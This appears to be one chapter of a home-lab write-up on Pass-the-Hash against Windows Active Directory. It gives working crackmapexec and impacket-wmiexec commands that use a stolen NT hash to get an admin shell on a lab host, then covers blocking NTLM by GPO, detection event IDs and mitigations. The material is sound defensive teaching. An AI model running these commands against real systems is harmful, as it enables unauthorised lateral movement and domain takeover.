# 05 · Pass-the-Hash

[⬅ 04 · RDP & BloodHound](04-rdp-hijack-bloodhound.md) · [README](../README.md) · Next: [06 · Lessons learned ➡](06-lessons-learned.md)

**MITRE ATT&CK:** [T1550.002 · Use Alternate Authentication Material: Pass the Hash](https://attack.mitre.org/techniques/T1550/002/)

## 🎯 The idea

With **NTLM**, the server never asks for the clear-text password. It asks for a response computed **from the hash**. So **holding the hash is the same as holding the password**, and there is nothing to crack.

We reuse the Domain Admin hash dumped from LSASS in [chapter 02](02-lsass-dump.md). It was stolen **before** LSASS was hardened, which is exactly what happens in real incidents.

```mermaid
sequenceDiagram
    participant K as KALI
    participant APP as WIN-APP
    K->>APP: NTLM NEGOTIATE (user: Administrateur)
    APP-->>K: CHALLENGE (random number)
    K->>APP: RESPONSE = f(challenge, NT hash) ← computed from the hash only
    APP-->>K: ✅ Authenticated as ESDOWN\Administrateur
```

> **Why didn't SMB signing (chapter 01) stop this?** Signing protects against a *man in the middle*. Here the attacker is a legitimate endpoint holding valid material. Note the `signing:True` in the proof below.

## ① Attack (from Kali)

**Quick check:**
```bash
crackmapexec smb 192.168.11.19 -u Administrateur -H <NT_HASH> -d esdown.local
```
- `-H` passes the **NT hash** instead of a password (`-p`).
- `-d` is the account's domain.

`(Pwn3d!)` = the account is administrator of the target.

**Remote shell:**
```bash
impacket-wmiexec -hashes :<NT_HASH> esdown.local/Administrateur@192.168.11.19
```
- `impacket-wmiexec` runs commands remotely **over WMI** (the mechanism from [chapter 03](03-wmi-lateral-movement.md)).
- `-hashes LM:NT` takes two hashes. LM is obsolete and left empty, hence the leading `:`.
- The target is written `domain/user@target`.

**✅ PROOF:** `Pwn3d!`, then `whoami` → `esdown\administrateur`, `hostname` → `WIN-APP`, without knowing the password.

![Pass-the-Hash succeeds despite signing:True](../images/05-pth/01-PROOF-pth-success.png)

## ② Hardening: GPO `Hardening-NTLM`

> ⚠️ **Take a snapshot first.** Blocking NTLM has side effects (see below).

*Computer Configuration → Policies → Windows Settings → Security Settings → Local Policies → Security Options*

| English | French | Value | Purpose |
|---|---|---|---|
| Network security: Restrict NTLM: Audit Incoming NTLM Traffic | …Restreindre NTLM : Auditer le trafic NTLM entrant | Enable auditing for all accounts | Log who uses NTLM |
| Network security: Restrict NTLM: Audit NTLM authentication in this domain | …Auditer l'authentification NTLM dans ce domaine | Enable all | Same, seen from the DC |
| Network security: Restrict NTLM: Incoming NTLM traffic | …Trafic NTLM entrant | **Deny all accounts** | Servers refuse NTLM |
| Network security: Restrict NTLM: NTLM authentication in this domain | …Authentification NTLM dans ce domaine | **Deny all** | DC stops validating NTLM |

![Choosing "Deny all"](../images/05-pth/02-gpo-deny-all.png)
![The four Restrict NTLM settings configured](../images/05-pth/03-gpo-ntlm-complete.png)

Then `gpupdate /force` on WIN-DC and WIN-APP, and **reboot WIN-APP**.

**⚠️ Side effect:** without NTLM only **Kerberos** is left, and Kerberos works with **names, not IP addresses**. `mstsc /v:192.168.11.19` or `\\192.168.11.19` will fail; use `WIN-APP.esdown.local`. This is why companies **audit for weeks** before blocking NTLM.

## ③ Verification

Replay both commands from Kali.

**✅ PROOF:** `STATUS_NOT_SUPPORTED`, no `Pwn3d!`, no shell.

![Pass-the-Hash rejected](../images/05-pth/04-PROOF-pth-blocked.png)

The blocked attempts are logged on WIN-APP:
```powershell
Get-WinEvent -LogName 'Microsoft-Windows-NTLM/Operational' -MaxEvents 10 | Format-List TimeCreated, Id, Message
```
**✅ PROOF:** event **4002**: *"NTLM server blocked: Incoming NTLM traffic to servers that is blocked"*. Events in the 8000 range are *audit* (NTLM was used); events in the 4000 range are *block*.

![Event 4002 in the NTLM Operational log](../images/05-pth/05-PROOF-event-4002.png)

## 🔍 Detection

- Event **4624** with *Logon Type 3*, *Authentication Package NTLM* and *Key Length 0*, from an unexpected source: a classic Pass-the-Hash signature
- The NTLM Operational log (8001–8004 audit, 4001–4004 block), collected centrally

## 💡 Lessons

Blocking NTLM is the ideal end state, but it usually comes **last** in a long project. A realistic defence against Pass-the-Hash combines:

| Control | Effect |
|---|---|
| **Protected Users** group | Members cannot use NTLM; credentials are not cached |
| **LAPS** | Unique local admin password per machine, so one stolen hash doesn't open every server |
| **Tiering** | Admin hashes never end up on lower-tier machines |
| **Credential Guard** | Hashes isolated from the OS by virtualisation |
| **NTLM audit → restrict** | Inventory who still needs NTLM, then block |

[⬅ 04 · RDP & BloodHound](04-rdp-hijack-bloodhound.md) · [README](../README.md) · Next: [06 · Lessons learned ➡](06-lessons-learned.md)
